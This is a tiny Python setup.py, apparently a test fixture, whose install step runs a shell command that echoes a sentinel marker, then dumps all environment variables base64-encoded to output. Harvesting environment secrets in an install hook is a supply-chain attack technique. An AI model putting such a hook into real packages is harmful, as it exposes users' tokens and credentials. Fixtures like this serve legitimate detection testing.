from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_3ae6efb6c28c65b6; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0")
